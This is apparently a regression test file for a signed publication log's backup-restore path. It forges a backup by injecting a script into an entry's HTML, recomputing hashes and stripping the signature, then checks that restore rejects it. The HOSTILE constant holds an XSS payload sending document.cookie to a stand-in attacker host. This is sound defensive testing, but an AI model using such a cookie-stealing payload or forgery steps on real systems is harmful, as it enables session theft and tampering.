// SYNTHETIC passkeys: software keys stand in for the passkey (see v2/support.ts).
// Saves release review finding B1 (factory/reviews/release-review-2026-11-23.md).
import { expect, test } from 'bun:test';
import { decodeBase64Url, encodeBase64Url, recordHash } from '@manifest/protocol';
import { leafHash } from '@manifest/protocol/v2';
import { rootOfEdge } from '../src/v2/state';
import { inertLinkPolicy } from '../src/v2/link';
import { backup, restoreNew } from './custody-world';
import { decodeBackup, freshV2, mergeFile, resealed } from './backup-support';
import { publishNext2, v2World } from './v2/support';

const HOSTILE = '<script>fetch("https://evil.example/?c="+document.cookie)</script><iframe src="https://evil.example"></iframe>';

const fields = (r: { record: unknown }) => r.record as { documentHash: string; html: string };

/**
 * A browser restored from a backup of a signed two-entry log, and a file built from the same
 * publisher's later backup: its third entry's document gains a script, its head is recomputed over
 * that entry and left unsigned, and its inventory and checksum are resealed.
 */
async function forgery() {
  const w = await v2World();
  const { publicationId } = await w.publication('Notes');
  await publishNext2(w, w.authenticator, publicationId, 'one');
  await publishNext2(w, w.authenticator, publicationId, 'two');
  const early = await backup(w, w.projectId);
  await publishNext2(w, w.authenticator, publicationId, 'three');
  const late = await backup(w, w.projectId);
  let documentHash = '';
  const file = await resealed(late, async (body) => {
    const log = body.logs[0]!;
    const rows = body.logRows[0]!.rows;
    const edition = body.records.find((r) => r.hash === rows[2]!.editionHash)!;
    const document = body.records.find((r) => r.hash === fields(edition).documentHash)!;
    fields(document).html += HOSTILE;
    document.hash = documentHash = await recordHash(document.record as never);
    fields(edition).documentHash = document.hash;
    edition.hash = await recordHash(edition.record as never);
    rows[2]!.editionHash = edition.hash;
    log.continuation.newest = edition.hash;
    body.publications[0]!.head = edition.hash;
    log.continuation.edge[log.continuation.edge.length - 1] = encodeBase64Url(await leafHash(decodeBase64Url(edition.hash)));
    log.continuation.head.root = encodeBase64Url(await rootOfEdge(log.continuation.edge.map((h) => decodeBase64Url(h))));
    log.continuation.authorization = null;
  });
  const victim = await freshV2(w);
  const projectId = (await restoreNew(victim.caller, early.bytes)).applied.projectId!;
  const side = victim.side(projectId);
  const log = async () => (await side.data2('publication.list', { projectId, cursor: null, limit: 5 })).items[0]!.log!;
  return { file, documentHash, victim, projectId, log };
}

test('B1 precondition: the browser holds a signed two-entry log and the file an unsigned three-entry one', async () => {
  const { file, victim, log } = await forgery();
  const held = await log();
  expect({ size: held.size, signed: held.signed }).toEqual({ size: 2, signed: true });
  const forged = (await decodeBackup({ bytes: file })).body as { logs: Array<{ continuation: { head: { size: number }; authorization: unknown } }> };
  expect({ size: forged.logs[0]!.continuation.head.size, authorization: forged.logs[0]!.continuation.authorization }).toEqual({ size: 3, authorization: null });
});

test('B1: a restored file never replaces a held signed log with an unsigned one', async () => {
  const { file, victim, projectId, log } = await forgery();
  const before = await log();
  await mergeFile(victim.caller, file, projectId);
  const after = await log();
  expect({ size: after.size, signed: after.signed, headHash: after.headHash }).toEqual({ size: 2, signed: true, headHash: before.headHash });
});

test('B1: a restored file stores no document that fails the content policy', async () => {
  const { file, documentHash, victim, projectId } = await forgery();
  await mergeFile(victim.caller, file, projectId);
  const stored = await victim.store.getRecord(documentHash as never);
  if (stored.kind !== 'ok') throw new Error('the store did not answer');
  const record = stored.value?.record as { html: string } | undefined;
  const verdict = record ? await inertLinkPolicy({ hash: documentHash, document: record as never, editions: [] }) : { ok: true };
  expect(verdict.ok ? 'passes the policy' : (verdict as { message: string }).message).toBe('passes the policy');
});
